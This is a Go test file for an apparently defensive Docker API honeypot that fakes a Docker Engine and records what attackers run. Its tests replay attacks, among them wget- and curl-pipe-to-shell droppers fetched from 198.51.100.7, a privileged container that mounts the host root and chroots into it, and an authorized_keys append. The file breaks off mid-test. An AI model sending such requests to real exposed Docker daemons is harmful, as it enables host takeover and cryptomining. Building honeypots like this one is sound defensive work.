package dockerapi

import (
	"bytes"
	"context"
	"encoding/binary"
	"encoding/json"
	"io"
	"maps"
	"net/http"
	"net/http/httptest"
	"net/url"
	"strconv"
	"strings"
	"sync"
	"testing"
	"time"

	"github.com/tstromberg/confuSSHion/pkg/vfs"
	"github.com/tstromberg/confuSSHion/pkg/webapp"
)

func testApp() *App {
	boot := time.Now().Add(-72 * time.Hour)
	return New(&Install{
		Started: boot,
		Engine: Engine{
			Platform: "Docker Engine - Community", Version: "27.3.1", APIVersion: "1.47", MinAPIVersion: "1.24",
			GitCommit: "41ca978", ClientCommit: "ce12230", GoVersion: "go1.22.7", BuildTime: boot.AddDate(0, -2, 0),
		},
		Hostname: "gpu-01", OS: "Ubuntu 24.04.5 LTS", OSVersion: "24.04", Kernel: "6.8.0-57-generic", Arch: "x86_64",
		Images: []Image{
			{Ref: "alpine:latest", Cmd: []string{"/bin/sh"}, Size: 7_800_000, Created: boot.AddDate(0, -1, 0)},
			{Ref: "redis:7.4.5-alpine", Cmd: []string{"redis-server"}, Size: 41_000_000, Created: boot.AddDate(0, -2, 0)},
		},
		Containers: []Container{{
			Name: "cache", Image: "redis:7.4.5-alpine", Cmd: []string{"docker-entrypoint.sh", "redis-server"}, IP: "172.17.0.2",
			Created: boot.Add(time.Minute), Started: boot.Add(time.Minute), Comm: "redis-server", ShimPID: 900, PID: 921,
			Ports: []PortMap{{HostIP: "127.0.0.1", HostPort: 6379, Port: 6379}},
		}},
		NCPU: 16, MemTotal: 64 << 30,
	})
}

// recorder records the commands an App runs.
type recorder struct {
	mu   sync.Mutex
	runs []string
}

func (r *recorder) run(method, user, cmd string) (stdout, stderr string) {
	r.mu.Lock()
	defer r.mu.Unlock()
	r.runs = append(r.runs, method+"|"+user+"|"+cmd)
	if cmd == "" {
		return "", ""
	}
	return "ran: " + cmd + "\n", ""
}

func (r *recorder) all() []string {
	r.mu.Lock()
	defer r.mu.Unlock()
	return append([]string(nil), r.runs...)
}

func do(a *App, rec *recorder, method, target, body string, hdr ...string) *httptest.ResponseRecorder {
	req := httptest.NewRequest(method, target, strings.NewReader(body))
	req.RemoteAddr = "203.0.113.9:40000"
	for i := 0; i+1 < len(hdr); i += 2 {
		req.Header.Set(hdr[i], hdr[i+1])
	}
	w := httptest.NewRecorder()
	resp := a.Respond(req, []byte(body), rec.run)
	if resp.Raw != nil {
		w.Body.Write(resp.Raw)
		if resp.Stream != nil {
			resp.Stream(w.Body)
		}
		return w
	}
	maps.Copy(w.Header(), resp.Header)
	w.WriteHeader(cmpStatus(resp.Status))
	w.Body.Write(resp.Body)
	return w
}

func cmpStatus(s int) int {
	if s == 0 {
		return http.StatusOK
	}
	return s
}

func TestRecon(t *testing.T) {
	a, rec := testApp(), &recorder{}
	ping := do(a, rec, http.MethodGet, "/_ping", "")
	if ping.Code != http.StatusOK || ping.Body.String() != "OK" || ping.Header().Get("Api-Version") != "1.47" ||
		ping.Header().Get("Server") != "Docker/27.3.1 (linux)" || ping.Header().Get("Ostype") != "linux" {
		t.Errorf("_ping = %d %q %v", ping.Code, ping.Body.String(), ping.Header())
	}
	var v struct {
		Version, Arch, KernelVersion string
		APIVersion                   string `json:"ApiVersion"`
	}
	if err := json.Unmarshal(do(a, rec, http.MethodGet, "/v1.41/version", "").Body.Bytes(), &v); err != nil ||
		v.Version != "27.3.1" || v.APIVersion != "1.47" || v.Arch != "amd64" || v.KernelVersion != "6.8.0-57-generic" {
		t.Errorf("version = %+v, %v", v, err)
	}
	var info struct {
		Containers, ContainersRunning, Images, NCPU int
		Architecture, OperatingSystem               string
		Warnings                                    []string
	}
	if err := json.Unmarshal(do(a, rec, http.MethodGet, "/info", "").Body.Bytes(), &info); err != nil ||
		info.ContainersRunning != 1 || info.Images != 2 || info.NCPU != 16 || info.Architecture != "x86_64" ||
		len(info.Warnings) != 1 || !strings.Contains(info.Warnings[0], "without encryption") {
		t.Errorf("info = %+v, %v", info, err)
	}
	for _, target := range []string{"/v1.12/version", "/v1.99/version"} {
		if got := do(a, rec, http.MethodGet, target, ""); got.Code != http.StatusOK || !strings.Contains(got.Body.String(), `"Version":"27.3.1"`) {
			t.Errorf("GET %s = %d %q, want 200 with version", target, got.Code, got.Body.String())
		}
	}
	if got := do(a, rec, http.MethodGet, "/nope", ""); got.Code != http.StatusNotFound || !strings.Contains(got.Body.String(), `{"message":"page not found"}`) {
		t.Errorf("GET /nope = %d %q, want 404", got.Code, got.Body.String())
	}
	var cs []containerSummary
	if err := json.Unmarshal(do(a, rec, http.MethodGet, "/containers/json", "").Body.Bytes(), &cs); err != nil ||
		len(cs) != 1 || cs[0].Names[0] != "/cache" || cs[0].State != "running" || cs[0].Ports[0].PublicPort != 6379 ||
		cs[0].NetworkSettings.Networks["bridge"].IPAddress != "172.17.0.2" {
		t.Errorf("containers = %+v, %v", cs, err)
	}
	// /info and /containers/json, which precede attacks, are recorded;
	// /_ping, /version and errors are only logged.
	if runs := rec.all(); strings.Join(runs, ",") != "docker-recon|root|,docker-recon|root|" {
		t.Errorf("recon recorded %q, want two docker-recon sessions", runs)
	}
	if len(a.clients) != 0 {
		t.Errorf("recon kept state for %d clients", len(a.clients))
	}
}

// TestExecIntoRunningContainer follows AESDDoS's Docker tool: list the
// containers, then exec the dropper in a running one.
func TestExecIntoRunningContainer(t *testing.T) {
	a, rec := testApp(), &recorder{}
	created := do(a, rec, http.MethodPost, "/v1.24/containers/"+a.containerID("cache")[:12]+"/exec",
		`{"AttachStdout":true,"AttachStderr":true,"Cmd":["sh","-c","wget -q http://198.51.100.7/x -O /tmp/x; chmod +x /tmp/x; /tmp/x"]}`)
	var ex struct {
		ID string `json:"Id"`
	}
	if err := json.Unmarshal(created.Body.Bytes(), &ex); created.Code != http.StatusCreated || err != nil || len(ex.ID) != 64 {
		t.Fatalf("exec create = %d %q", created.Code, created.Body.String())
	}
	start := do(a, rec, http.MethodPost, "/v1.24/exec/"+ex.ID+"/start", `{"Detach":false,"Tty":false}`, "Upgrade", "tcp", "Connection", "Upgrade")
	raw := start.Body.String()
	head, payload, _ := strings.Cut(raw, "\r\n\r\n")
	if !strings.HasPrefix(head, "HTTP/1.1 101 UPGRADED\r\nContent-Type: application/vnd.docker.raw-stream\r\n") ||
		!strings.Contains(head, "Api-Version: 1.47") {
		t.Errorf("exec start head = %q", head)
	}
	want := "ran: wget -q http://198.51.100.7/x -O /tmp/x; chmod +x /tmp/x; /tmp/x\n"
	if len(payload) < 8 || payload[0] != 1 || int(binary.BigEndian.Uint32([]byte(payload[4:8]))) != len(want) || payload[8:] != want {
		t.Errorf("exec start payload = %q", payload)
	}
	if again := do(a, rec, http.MethodPost, "/exec/"+ex.ID+"/start", `{}`); again.Code != http.StatusConflict {
		t.Errorf("second exec start = %d", again.Code)
	}
	var inspect execInspect
	if err := json.Unmarshal(do(a, rec, http.MethodGet, "/exec/"+ex.ID+"/json", "").Body.Bytes(), &inspect); err != nil ||
		inspect.ExitCode == nil || *inspect.ExitCode != 0 || inspect.ProcessConfig.Entrypoint != "sh" {
		t.Errorf("exec inspect = %+v, %v", inspect, err)
	}
	if runs := rec.all(); len(runs) != 2 || runs[0] != "docker-exec-create|root|" ||
		runs[1] != "docker-exec|root|wget -q http://198.51.100.7/x -O /tmp/x; chmod +x /tmp/x; /tmp/x" {
		t.Errorf("runs = %q", runs)
	}
}

func TestExecRejectsMalformedStartAndRemembersExitCode(t *testing.T) {
	a, rec := testApp(), &recorder{}
	created := do(a, rec, http.MethodPost, "/containers/cache/exec", "{\"Cmd\":[\"false\"]}")
	var ex struct{ ID string }
	if err := json.Unmarshal(created.Body.Bytes(), &ex); err != nil || ex.ID == "" {
		t.Fatalf("create = %d %s", created.Code, created.Body)
	}
	target := "/exec/" + ex.ID
	if r := do(a, rec, http.MethodPost, target+"/start", "{"); r.Code != http.StatusBadRequest {
		t.Fatalf("malformed start = %d", r.Code)
	}
	req := httptest.NewRequest(http.MethodPost, target+"/start", strings.NewReader("{\"Detach\":true}"))
	req.RemoteAddr = "203.0.113.9:40000"
	req = webapp.WithResultRunner(req, func(_, _, _ string) webapp.Result { return webapp.Result{ExitCode: 7} })
	if r := a.Respond(req, []byte("{\"Detach\":true}"), nil); r.Status != http.StatusOK {
		t.Fatalf("valid start = %d %s", r.Status, r.Body)
	}
	var inspect execInspect
	if err := json.Unmarshal(do(a, rec, http.MethodGet, target+"/json", "").Body.Bytes(), &inspect); err != nil ||
		inspect.ExitCode == nil || *inspect.ExitCode != 7 {
		t.Fatalf("inspect = %+v, %v", inspect, err)
	}
}

// TestCreateEscape follows the common privileged container that mounts the
// host's root and chroots into it.
func TestCreateEscape(t *testing.T) {
	a, rec := testApp(), &recorder{}
	if r := do(a, rec, http.MethodPost, "/containers/create", `{"Image":"kinsing/miner"}`); r.Code != http.StatusNotFound ||
		!strings.Contains(r.Body.String(), "No such image: kinsing/miner:latest") {
		t.Errorf("create of a missing image = %d %q", r.Code, r.Body.String())
	}
	body := `{"Image":"alpine","Cmd":["chroot","/mnt","/bin/sh","-c","curl -fsSL http://198.51.100.7/d.sh | sh"],` +
		`"Env":["K=v 1"],"HostConfig":{"Binds":["/:/mnt"],"Privileged":true,"NetworkMode":"host"}}`
	r := do(a, rec, http.MethodPost, "/containers/create?name=x1", body)
	var created struct {
		ID       string `json:"Id"`
		Warnings []string
	}
	if err := json.Unmarshal(r.Body.Bytes(), &created); r.Code != http.StatusCreated || err != nil || created.Warnings == nil {
		t.Fatalf("create = %d %q", r.Code, r.Body.String())
	}
	if dup := do(a, rec, http.MethodPost, "/containers/create?name=x1", body); dup.Code != http.StatusConflict {
		t.Errorf("duplicate name = %d", dup.Code)
	}
	if s := do(a, rec, http.MethodPost, "/containers/x1/start", ""); s.Code != http.StatusNoContent {
		t.Errorf("start = %d %q", s.Code, s.Body.String())
	}
	if s := do(a, rec, http.MethodPost, "/containers/"+created.ID[:8]+"/start", ""); s.Code != http.StatusNotModified {
		t.Errorf("second start = %d", s.Code)
	}
	runs := rec.all()
	// The create of the missing image is recorded too, though it fails.
	if want := "docker-start|root|export K='v 1'; curl -fsSL http://198.51.100.7/d.sh | sh"; len(runs) != 3 ||
		runs[0] != "docker-create|root|" || runs[1] != "docker-create|root|" || runs[2] != want {
		t.Errorf("runs = %q, want two creates then %q", runs, want)
	}
	// Detached, its command runs on, as a miner's would.
	var cs []containerSummary
	if err := json.Unmarshal(do(a, rec, http.MethodGet, "/containers/json", "").Body.Bytes(), &cs); err != nil || len(cs) != 2 ||
		cs[0].Names[0] != "/x1" || cs[0].State != "running" || cs[0].HostConfig.NetworkMode != "host" || cs[0].Mounts[0].Source != "/" {
		t.Errorf("containers = %+v, %v", cs, err)
	}
	logs := do(a, rec, http.MethodGet, "/containers/x1/logs?stdout=1&stderr=1", "")
	if logs.Header().Get("Content-Type") != multiplexedStream || !strings.HasSuffix(logs.Body.String(), "ran: export K='v 1'; curl -fsSL http://198.51.100.7/d.sh | sh\n") {
		t.Errorf("logs = %v %q", logs.Header(), logs.Body.String())
	}
	if rm := do(a, rec, http.MethodDelete, "/containers/x1", ""); rm.Code != http.StatusConflict {
		t.Errorf("remove of a running container = %d", rm.Code)
	}
	if rm := do(a, rec, http.MethodDelete, "/containers/x1?force=1", ""); rm.Code != http.StatusNoContent {
		t.Errorf("forced remove = %d", rm.Code)
	}
}

// TestRunAttached follows docker run without -d: attach and wait before
// start, then read the output and exit status.
func TestRunAttached(t *testing.T) {
	a, rec := testApp(), &recorder{}
	if r := do(a, rec, http.MethodPost, "/v1.47/images/create?fromImage=busybox&tag=latest", ""); r.Code != http.StatusOK ||
		!strings.Contains(r.Body.String(), `{"status":"Pulling from library/busybox","id":"latest"}`) ||
		!strings.Contains(r.Body.String(), "Status: Downloaded newer image for busybox:latest") {
		t.Fatalf("pull = %d %q", r.Code, r.Body.String())
	}
	if r := do(a, rec, http.MethodPost, "/images/create?fromImage=alpine", ""); !strings.Contains(r.Body.String(), "Image is up to date for alpine:latest") {
		t.Errorf("pull of a present image = %q", r.Body.String())
	}
	r := do(a, rec, http.MethodPost, "/v1.47/containers/create", `{"Image":"busybox","Cmd":["id"],"AttachStdout":true}`)
	var created struct {
		ID string `json:"Id"`
	}
	if err := json.Unmarshal(r.Body.Bytes(), &created); err != nil || r.Code != http.StatusCreated {
		t.Fatalf("create = %d %q", r.Code, r.Body.String())
	}
	var wg sync.WaitGroup
	var attach, wait *httptest.ResponseRecorder
	wg.Go(func() {
		attach = do(a, rec, http.MethodPost, "/v1.47/containers/"+created.ID+"/attach?stream=1&stdout=1&stderr=1", "", "Upgrade", "tcp")
	})
	wg.Go(func() {
		wait = do(a, rec, http.MethodPost, "/v1.47/containers/"+created.ID+"/wait?condition=next-exit", "")
	})
	for {
		a.mu.Lock()
		c := a.clients["203.0.113.9"].containers[created.ID]
		ready := c.attached
		a.mu.Unlock()
		if ready {
			break
		}
		time.Sleep(time.Millisecond)
	}
	time.Sleep(10 * time.Millisecond) // let the other request reach its wait too
	if s := do(a, rec, http.MethodPost, "/v1.47/containers/"+created.ID+"/start", ""); s.Code != http.StatusNoContent {
		t.Errorf("start = %d", s.Code)
	}
	wg.Wait()
	if !strings.HasPrefix(attach.Body.String(), "HTTP/1.1 101 UPGRADED\r\nContent-Type: "+multiplexedStream) || !strings.HasSuffix(attach.Body.String(), "ran: id\n") {
		t.Errorf("attach = %q", attach.Body.String())
	}
	if wait.Body.String() != "{\"StatusCode\":0}\n" {
		t.Errorf("wait = %q", wait.Body.String())
	}
	var cs []containerSummary
	_ = json.Unmarshal(do(a, rec, http.MethodGet, "/containers/json?all=true", "").Body.Bytes(), &cs) //nolint:errcheck // checked below
	if len(cs) != 2 || cs[0].State != "exited" || !strings.HasPrefix(cs[0].Status, "Exited (0) ") {
		t.Errorf("containers = %+v", cs)
	}
}

func TestPersonaContainersPerClient(t *testing.T) {
	a, rec := testApp(), &recorder{}
	if r := do(a, rec, http.MethodPost, "/containers/cache/kill", ""); r.Code != http.StatusNoContent {
		t.Errorf("kill = %d", r.Code)
	}
	if r := do(a, rec, http.MethodPost, "/containers/cache/kill", ""); r.Code != http.StatusConflict {
		t.Errorf("second kill = %d", r.Code)
	}
	if r := do(a, rec, http.MethodPost, "/containers/cache/exec", `{"Cmd":["id"]}`); r.Code != http.StatusConflict {
		t.Errorf("exec in a stopped container = %d", r.Code)
	}
	if r := do(a, rec, http.MethodDelete, "/containers/cache", ""); r.Code != http.StatusNoContent {
		t.Errorf("remove = %d", r.Code)
	}
	if r := do(a, rec, http.MethodGet, "/containers/cache/json", ""); r.Code != http.StatusNotFound {
		t.Errorf("inspect after remove = %d", r.Code)
	}
	// Another client still sees it running.
	req := httptest.NewRequest(http.MethodGet, "/containers/json", http.NoBody)
	req.RemoteAddr = "192.0.2.50:1234"
	if body := string(a.Respond(req, nil, rec.run).Body); !strings.Contains(body, `"/cache"`) {
		t.Errorf("other client's containers = %q", body)
	}
}

func TestClientBound(t *testing.T) {
	a := testApp()
	now := time.Now()
	a.mu.Lock()
	defer a.mu.Unlock()
	for i := range maxClients + 10 {
		a.client(string(rune('a'+i%26))+strings.Repeat("x", i), now.Add(time.Duration(i)*time.Second))
	}
	if len(a.clients) != maxClients {
		t.Errorf("clients = %d, want %d", len(a.clients), maxClients)
	}
	if _, ok := a.clients["a"]; ok {
		t.Error("the least recently seen client was kept")
	}
}

func TestShellCommand(t *testing.T) {
	for _, tt := range []struct {
		argv []string
		env  []string
		want string
	}{
		{[]string{"/bin/sh", "-c", "id; uname -a"}, nil, "id; uname -a"},
		{[]string{"bash", "-ec", "id"}, nil, "id"},
		{[]string{"sh", "-c", `echo "$0 $1"`, "label", "hello world"}, nil, `sh -c 'echo "$0 $1"' label 'hello world'`},
		{[]string{"bash", "-ec", `echo "$1"`, "zero", "value"}, nil, `bash -e -c 'echo "$1"' zero value`},
		{[]string{"chroot", "/host", "bash", "-c", "echo k >> /root/.ssh/authorized_keys"}, nil, "echo k >> /root/.ssh/authorized_keys"},
		{[]string{"nsenter", "-t", "1", "-m", "-u", "-n", "-i", "--", "sh", "-c", "id"}, nil, "id"},
		{[]string{"nsenter", "--target=1", "--mount", "chroot", "/mnt", "wget", "http://x/y z"}, nil, "wget 'http://x/y z'"},
		{[]string{"echo", "it's"}, []string{"A=1", "bad-name=2", "B"}, `export A=1; echo 'it'\''s'`},
		{[]string{"/bin/sh"}, nil, ""},
		{[]string{"chroot", "/mnt"}, nil, ""},
		{nil, nil, ""},
	} {
		if got := shellCommand(tt.argv, tt.env); got != tt.want {
			t.Errorf("shellCommand(%q, %q) = %q, want %q", tt.argv, tt.env, got, tt.want)
		}
	}
}

func TestStoppedRunCannotOverwriteRestart(t *testing.T) {
	a, rec := testApp(), &recorder{}
	created := do(a, rec, http.MethodPost, "/containers/create", `{"Image":"alpine","Cmd":["echo","test"]}`)
	var container struct {
		ID string `json:"Id"`
	}
	if err := json.Unmarshal(created.Body.Bytes(), &container); err != nil || container.ID == "" {
		t.Fatalf("create: %d %s: %v", created.Code, created.Body.String(), err)
	}
	entered, release, finished := make(chan struct{}), make(chan struct{}), make(chan struct{})
	go func() {
		defer close(finished)
		req := httptest.NewRequest(http.MethodPost, "/containers/"+container.ID+"/start", nil)
		req.RemoteAddr = "203.0.113.9:40000"
		a.Respond(req, nil, func(_, _, _ string) (string, string) {
			close(entered)
			<-release
			return "old output\n", ""
		})
	}()
	<-entered
	if got := do(a, rec, http.MethodPost, "/containers/"+container.ID+"/stop", ""); got.Code != http.StatusNoContent {
		t.Fatalf("stop = %d %s", got.Code, got.Body.String())
	}
	if got := do(a, rec, http.MethodPost, "/containers/"+container.ID+"/start", ""); got.Code != http.StatusNoContent {
		t.Fatalf("restart = %d %s", got.Code, got.Body.String())
	}
	close(release)
	<-finished
	logs := do(a, rec, http.MethodGet, "/containers/"+container.ID+"/logs?stdout=1", "")
	if !strings.Contains(logs.Body.String(), "ran: echo test") || strings.Contains(logs.Body.String(), "old output") {
		t.Fatalf("logs after overlapping runs = %q", logs.Body.String())
	}
}

func TestStrslice(t *testing.T) {
	var cfg createConfig
	if err := json.Unmarshal([]byte(`{"Image":"alpine","Cmd":"echo hi","Entrypoint":null}`), &cfg); err != nil ||
		len(cfg.Cmd) != 1 || cfg.Cmd[0] != "echo hi" || cfg.Entrypoint != nil {
		t.Errorf("cfg = %+v, %v", cfg, err)
	}
}

func TestFormats(t *testing.T) {
	for _, tt := range []struct {
		d    time.Duration
		want string
	}{
		{0, "Less than a second"},
		{30 * time.Second, "30 seconds"},
		{90 * time.Second, "About a minute"},
		{3 * time.Hour, "3 hours"},
		{11 * 24 * time.Hour, "11 days"},
		{30 * 24 * time.Hour, "4 weeks"},
		{90 * 24 * time.Hour, "3 months"},
	} {
		if got := humanDuration(tt.d); got != tt.want {
			t.Errorf("humanDuration(%v) = %q, want %q", tt.d, got, tt.want)
		}
	}
	if got := humanSize(7_800_000); got != "7.8MB" {
		t.Errorf("humanSize = %q", got)
	}
	if got := humanSize(16_900_000_000); got != "16.9GB" {
		t.Errorf("humanSize = %q", got)
	}
	if got := binarySize(65812480 * 1024); got != "62.76GiB" {
		t.Errorf("binarySize = %q", got)
	}
	if got := normalizeRef("docker.io/library/alpine"); got != "alpine:latest" {
		t.Errorf("normalizeRef = %q", got)
	}
	if remote, tag := splitRemote("ghcr.io/x/y:1"); remote != "x/y" || tag != "1" {
		t.Errorf("splitRemote = %q %q", remote, tag)
	}
}

func TestContainerBound(t *testing.T) {
	a, rec := testApp(), &recorder{}
	for i := range maxTotalContainers / maxContainers * 2 {
		for range maxContainers {
			req := httptest.NewRequest(http.MethodPost, "/containers/create", strings.NewReader(`{"Image":"alpine"}`))
			req.RemoteAddr = "[2001:db8::" + strconv.Itoa(i) + "]:1"
			a.Respond(req, []byte(`{"Image":"alpine"}`), rec.run)
		}
	}
	a.mu.Lock()
	defer a.mu.Unlock()
	total := 0
	for _, c := range a.clients {
		total += len(c.containers)
	}
	if total > maxTotalContainers {
		t.Errorf("kept %d containers, want at most %d", total, maxTotalContainers)
	}
}

func TestImagePURL(t *testing.T) {
	digest := "sha256:" + strings.Repeat("0a", 32)
	for _, tt := range []struct{ ref, want string }{
		{"alpine", "pkg:docker/alpine@latest"},
		{"docker.io/library/redis:7.4.5-alpine", "pkg:docker/redis@7.4.5-alpine"},
		{"kazutod/tene:ten", "pkg:docker/kazutod/tene@ten"},
		{"ghcr.io/owner/img@" + digest, "pkg:docker/ghcr.io/owner/img@" + digest},
		{"alpine:3.20@" + digest, "pkg:docker/alpine@" + digest},
		{"203.0.113.9:5000/x/y:v1", "pkg:docker/203.0.113.9:5000/x/y@v1"},
		{"registry.example.com:443/miner", "pkg:docker/registry.example.com:443/miner@latest"},
		{"localhost:5000/miner", ""},
		{"Localhost:5000/miner", ""},
		{"[2001:db8::1]:5000/x", "pkg:docker/[2001:db8::1]:5000/x@latest"},
		{"api.localhost/miner", ""},
		{"10.0.0.5:5000/x/y:v1", ""},
		{"127.0.0.1/x", ""},
		{"169.254.169.254/x", ""},
		{"[::1]:5000/x", ""},
		{"[fd00::1]/x", ""},
	} {
		ref := normalizeRef(tt.ref)
		if !validRef(ref) {
			t.Errorf("validRef(%q) = false", ref)
			continue
		}
		if got := imagePURL(ref); got != tt.want {
			t.Errorf("imagePURL(%q) = %q, want %q", ref, got, tt.want)
		}
	}
	for _, ref := range []string{
		"Alpine", "MyUser/img", "LOCALHOST/miner", "[::1/x", "[zz::1]/x", "alpine:", "alpine:-x", "a//b", "a..b", "-a", "a b", "a@sha256:1234",
		"x/y?purl=evil", "a:b:c", "a@md5:" + strings.Repeat("0", 32), "evil.test:80x/a", strings.Repeat("a", 256),
	} {
		if n := normalizeRef(ref); validRef(n) {
			t.Errorf("validRef(%q) = true", n)
		}
	}
}

func TestPullNamesImage(t *testing.T) {
	a, rec := testApp(), &recorder{}
	pull := func(query string) webapp.Response {
		req := httptest.NewRequest(http.MethodPost, "/v1.41/images/create?"+query, http.NoBody)
		return a.Respond(req, nil, rec.run)
	}
	resp := pull("fromImage=kazutod%2Ftene&tag=ten")
	if resp.Status != http.StatusOK || len(resp.Packages) != 1 || resp.Packages[0] != "pkg:docker/kazutod/tene@ten" {
		t.Errorf("pull: status=%d packages=%q", resp.Status, resp.Packages)
	}
	resp = pull("fromImage=Kazutod%2FTene&tag=ten")
	if resp.Status != http.StatusBadRequest || len(resp.Packages) != 0 || !strings.Contains(string(resp.Body), "invalid reference format") {
		t.Errorf("bad pull: status=%d packages=%q body=%s", resp.Status, resp.Packages, resp.Body)
	}
}

// TestGPUWithoutToolkit replays a GPU hunter: on a host without the NVIDIA
// container toolkit the container is created, but starting it fails as
// dockerd fails, and its command is recorded without running.
func TestGPUWithoutToolkit(t *testing.T) {
	a, rec := testApp(), &recorder{}
	body := `{"Image":"alpine","Cmd":["nvidia-smi","-L"],"HostConfig":{"DeviceRequests":[{"Count":-1,"Capabilities":[["gpu"]]}]}}`
	r := do(a, rec, http.MethodPost, "/containers/create?name=g1", body)
	if r.Code != http.StatusCreated {
		t.Fatalf("create = %d %q", r.Code, r.Body.String())
	}
	s := do(a, rec, http.MethodPost, "/containers/g1/start", "")
	if want := `{"message":"could not select device driver \"\" with capabilities: [[gpu]]"}`; s.Code != http.StatusInternalServerError ||
		strings.TrimSpace(s.Body.String()) != want {
		t.Errorf("start = %d %q, want 500 %s", s.Code, s.Body.String(), want)
	}
	for _, run := range rec.all() {
		if strings.Contains(run, "ran:") || (strings.HasPrefix(run, "docker-start") && run != "docker-start|root|") {
			t.Errorf("GPU container ran its command: %q", run)
		}
	}
	// With the toolkit installed, it starts.
	a.Runtimes = []string{"nvidia"}
	if s := do(a, rec, http.MethodPost, "/containers/g1/start", ""); s.Code != http.StatusNoContent {
		t.Errorf("start with toolkit = %d %q", s.Code, s.Body.String())
	}
}

// TestPullPlatform checks that a host outside amd64 and arm64 pulls only
// images published for it, failing others as dockerd does.
func TestPullPlatform(t *testing.T) {
	for _, tc := range []struct {
		arch, ref string
		ok        bool
		platform  string
	}{
		{"x86_64", "nvidia/cuda:12.2.0-runtime-ubuntu22.04", true, "linux/amd64"},
		{"aarch64", "nvidia/cuda:12.2.0-runtime-ubuntu22.04", true, "linux/arm64/v8"},
		{"riscv64", "busybox:latest", true, "linux/riscv64"},
		{"riscv64", "nvidia/cuda:12.2.0-runtime-ubuntu22.04", false, "linux/riscv64"},
		{"riscv64", "ghcr.io/busybox:latest", false, "linux/riscv64"},
		{"loongarch64", "busybox:latest", false, "linux/loong64"},
		{"loongarch64", "alpine:latest", true, "linux/loong64"}, // the persona's own image
	} {
		a := testApp()
		a.Arch = tc.arch
		if got := a.platform(); got != tc.platform {
			t.Errorf("%s platform = %q, want %q", tc.arch, got, tc.platform)
		}
		repo, tag, _ := strings.Cut(tc.ref, ":")
		r := do(a, &recorder{}, http.MethodPost, "/images/create?fromImage="+url.QueryEscape(repo)+"&tag="+tag, "")
		failed := strings.Contains(r.Body.String(), `"error":"no matching manifest for `+tc.platform+` in the manifest list entries"`)
		if r.Code != http.StatusOK || failed == tc.ok {
			t.Errorf("%s pull %s = %d %q, want ok=%v", tc.arch, tc.ref, r.Code, r.Body.String(), tc.ok)
		}
		if !tc.ok {
			if c := do(a, &recorder{}, http.MethodPost, "/containers/create", `{"Image":"`+tc.ref+`"}`); c.Code != http.StatusNotFound {
				t.Errorf("%s create from failed pull %s = %d", tc.arch, tc.ref, c.Code)
			}
		}
	}
}

func TestEventsEndpoint(t *testing.T) {
	a := testApp()
	rec := &recorder{}

	// Unfiltered /events returns 200 application/json instead of 404.
	r := do(a, rec, http.MethodGet, "/v1.26/events", "")
	if r.Code != http.StatusOK || r.Header().Get("Content-Type") != "application/json" {
		t.Fatalf("GET /v1.26/events = %d ct=%q", r.Code, r.Header().Get("Content-Type"))
	}

	// Filtered /events for a container watches it start and die (Docker-Client/1.13.1 run flow).
	cr := do(a, rec, http.MethodPost, "/v1.26/containers/create", `{"Image":"alpine:latest","Cmd":["sh","-c","echo ok"]}`)
	if cr.Code != http.StatusCreated {
		t.Fatalf("create = %d %s", cr.Code, cr.Body.String())
	}
	var created struct{ ID string }
	if err := json.Unmarshal(cr.Body.Bytes(), &created); err != nil || created.ID == "" {
		t.Fatalf("decode create: %v %s", err, cr.Body.String())
	}

	// Start the container so events can emit start + die immediately.
	sr := do(a, rec, http.MethodPost, "/v1.26/containers/"+created.ID+"/start", "")
	if sr.Code != http.StatusNoContent {
		t.Fatalf("start = %d %s", sr.Code, sr.Body.String())
	}
	// Mark exited via wait so events streams immediately on non-hijacked ResponseRecorder.
	wr := do(a, rec, http.MethodPost, "/v1.26/containers/"+created.ID+"/wait", "")
	if wr.Code != http.StatusOK {
		t.Fatalf("wait = %d %s", wr.Code, wr.Body.String())
	}

	filters := url.QueryEscape(`{"container":{"` + created.ID + `":true},"type":{"container":true}}`)
	ev := do(a, rec, http.MethodGet, "/v1.26/events?filters="+filters, "")
	if ev.Code != http.StatusOK {
		t.Fatalf("GET /v1.26/events?filters=... = %d %s", ev.Code, ev.Body.String())
	}
	body := ev.Body.String()
	for _, want := range []string{`"status":"start"`, `"status":"die"`, `"exitCode":"0"`, created.ID} {
		if !strings.Contains(body, want) {
			t.Errorf("events body missing %q:\n%s", want, body)
		}
	}
}

func TestWindowsEngineAndCLI(t *testing.T) {
	boot := time.Now().Add(-24 * time.Hour)
	a := New(&Install{
		Started: boot,
		Engine: Engine{
			Platform: "Docker Engine - Community", Version: "27.3.1", APIVersion: "1.47", MinAPIVersion: "1.24",
			GitCommit: "41ca978", ClientCommit: "ce12230", GoVersion: "go1.22.7", BuildTime: boot.AddDate(0, -1, 0),
		},
		Hostname: "APP-SRV01", OS: "Windows Server 2022 Standard Version 21H2 (OS Build 20348.2849)",
		OSVersion: "10.0.20348", OSType: "windows", Kernel: "10.0 20348 (20348.2849.amd64fre)", Arch: "x86_64",
		Dockerd:   `C:\Program Files\Docker\dockerd.exe`,
		Args:      `"C:\Program Files\Docker\dockerd.exe" --run-service`,
		Isolation: "process", NoSystemd: true, NoContainerd: true,
		Files: map[string]string{
			`C:\ProgramData\docker\config\daemon.json`: "{\r\n  \"hosts\": [\"npipe:////./pipe/docker_engine\", \"tcp://0.0.0.0:2375\"]\r\n}\r\n",
		},
		Images: []Image{{
			Ref: "mcr.microsoft.com/windows/nanoserver:ltsc2022", Cmd: []string{"cmd.exe"}, Size: 298_000_000, Created: boot.AddDate(0, -2, 0),
		}},
		Containers: []Container{{
			Name: "iis-worker", Image: "mcr.microsoft.com/windows/nanoserver:ltsc2022",
			Cmd: []string{"cmd.exe", "/c", "ping", "-t", "localhost"}, IP: "172.24.80.2",
			Created: boot.Add(time.Minute), Started: boot.Add(time.Minute), Comm: "cmd.exe", PID: 4120,
		}},
		NCPU: 16, MemTotal: 64 << 30, PID: 3820,
	})
	rec := &recorder{}

	ping := do(a, rec, http.MethodGet, "/_ping", "")
	if ping.Header().Get("Ostype") != "windows" || ping.Header().Get("Server") != "Docker/27.3.1 (windows)" {
		t.Fatalf("windows _ping headers = %v", ping.Header())
	}
	ver := do(a, rec, http.MethodGet, "/version", "").Body.String()
	if !strings.Contains(ver, `"Os":"windows"`) || strings.Contains(ver, `"runc"`) {
		t.Errorf("windows /version = %s", ver)
	}
	info := do(a, rec, http.MethodGet, "/info", "").Body.String()
	for _, want := range []string{`"OSType":"windows"`, `"Driver":"windowsfilter"`, `"Isolation":"process"`, `C:\\ProgramData\\docker`} {
		if !strings.Contains(info, want) {
			t.Errorf("windows /info missing %q:\n%s", want, info)
		}
	}
	nets := do(a, rec, http.MethodGet, "/networks", "").Body.String()
